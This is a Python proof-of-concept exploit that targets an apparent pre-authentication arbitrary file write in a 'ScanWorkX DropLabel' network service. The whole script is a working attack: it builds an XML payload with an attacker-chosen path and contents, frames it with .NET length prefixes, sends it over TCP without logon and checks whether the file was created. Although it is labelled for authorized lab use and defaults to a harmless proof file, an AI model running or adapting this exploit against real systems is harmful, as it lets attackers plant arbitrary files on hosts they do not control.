#!/usr/bin/env python3
"""
swx_droplabel.py - ScanWorkX DropLabel unauthenticated arbitrary file write PoC.

Authorized lab use only.

Vulnerable path (pre-auth, RunLoopEncryptedData -> DropLabelFile):
    string path     = <DropLabel>.InnerText;              // attacker-controlled
    string[] lines  = <Contents>.InnerText.Split('\n');   // attacker-controlled
    File.WriteAllLines(path, lines);                       // arbitrary write
So one request writes an arbitrary TEXT file anywhere the service account can write.

Same .NET string framing / UTF-8 response decode as the other working scripts.

Usage:
    python swx_droplabel.py                                          # default proof file
    python swx_droplabel.py <host> <port>
    python swx_droplabel.py <host> <port> "C:\\path\\out.txt" "line1\\nline2"
"""

import socket
import sys
from xml.sax.saxutils import escape


def write_string(payload: bytes) -> bytes:
    out = bytearray()
    n = len(payload)
    while n >= 0x80:
        out.append((n & 0x7F) | 0x80)
        n >>= 7
    out.append(n)
    return bytes(out) + payload


def read_string(sock: socket.socket) -> bytes:
    length = 0
    shift = 0
    while True:
        b = sock.recv(1)
        if not b:
            raise ConnectionError("connection closed while reading length prefix")
        b = b[0]
        length |= (b & 0x7F) << shift
        if not (b & 0x80):
            break
        shift += 7
    buf = bytearray()
    while len(buf) < length:
        chunk = sock.recv(length - len(buf))
        if not chunk:
            raise ConnectionError("connection closed while reading body")
        buf.extend(chunk)
    return bytes(buf)


def build_payload(path: str, contents: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        "<Scanworks>"
        "<DropLabel>" + escape(path) + "</DropLabel>"
        "<Contents>" + escape(contents) + "</Contents>"
        "</Scanworks>"
    ).encode("utf-8")


def main() -> int:
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 20001
    path = sys.argv[3] if len(sys.argv) > 3 else r"C:\ProgramData\swx_write_proof.txt"
    # \n in the CLI arg becomes real newlines -> multiple lines via File.WriteAllLines
    contents = (sys.argv[4] if len(sys.argv) > 4
                else "swx-droplabel-poc\nunauthenticated arbitrary write").replace("\\n", "\n")

    payload = build_payload(path, contents)
    print(f"[*] Connecting to {host}:{port} ...")
    try:
        with socket.create_connection((host, port), timeout=5) as sock:
            sock.settimeout(15)
            print(f"[*] Writing (no logon): {path}")
            sock.sendall(write_string(payload))
            resp = read_string(sock).decode("utf-8", errors="replace")
    except (socket.timeout, ConnectionError, OSError) as exc:
        print(f"[-] No usable response: {exc}")
        return 1

    print("[*] Server response:")
    print("    " + resp.strip())
    if "created" in resp.lower():
        print("\n[+] Server reports the file was created (its own File.Exists check passed).")
        import ntpath
        print(f"    Validate independently with the directory read:")
        print(f"      python swx_geticonfiles.py {host} {port} \"{ntpath.dirname(path)}\"")
    else:
        print("\n[-] Server did not confirm creation (path not writable by the service "
              "account, or directory missing).")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())

